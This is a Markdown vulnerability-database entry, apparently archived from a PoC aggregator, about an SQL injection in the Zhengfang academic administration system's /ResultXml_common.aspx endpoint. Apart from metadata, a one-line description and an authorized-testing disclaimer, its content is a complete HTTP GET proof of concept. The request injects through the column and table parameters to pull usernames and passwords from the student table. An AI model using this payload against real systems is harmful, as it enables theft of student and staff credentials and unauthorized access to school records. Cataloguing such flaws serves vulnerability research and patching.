---
title: 正方教务系统 /ResultXml_common.aspx 路径存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 正方教务系统
published: '2023-03-24'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/48af1ac8-8e29-4517-8cbc-b3103c5f5345
biupoc_url: https://poc.biu.life/ti/OaCfQ6SX1AMWS7wNPgeRF5O0uT1lQ4JlkjFbH4CqLvVJQsQrkN5qJrT5_rZgEcE-3HofecVZAmPiwm3rt-K6JLDp8edfjRpVz1NXtzoI9Cefk9bRXrP1Bu2W-dLsYcCI
references: []
---

# 正方教务系统 /ResultXml_common.aspx 路径存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OaCfQ6SX1AMWS7wNPgeRF5O0uT1lQ4JlkjFbH4CqLvVJQsQrkN5qJrT5_rZgEcE-3HofecVZAmPiwm3rt-K6JLDp8edfjRpVz1NXtzoI9Cefk9bRXrP1Bu2W-dLsYcCI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：正方教务系统
- **收录日期**：2023-03-24
- **PoC 状态**：Public

## 描述

正方教务系统 /ResultXml_common.aspx 路径存在SQL注入漏洞

## PoC

```http
GET /ResultXml_common.aspx?k=%&column='[username='||xh||']['||'passwd='||mm||']'&table=xsjbxxb+where+rownum<=10--+ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Cookie: JSESSIONID=098DD6A1CCA0D3EE9CB8484C62B413E4; route=a7dcef3bb2d661a0ccea768068853fda
Testhead: TestValue
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2023/2023_正方教务系统-resultxml-common-aspx-路径存在sql注入漏洞.http`](../../pocs/2023/2023_正方教务系统-resultxml-common-aspx-路径存在sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/48af1ac8-8e29-4517-8cbc-b3103c5f5345
- 无
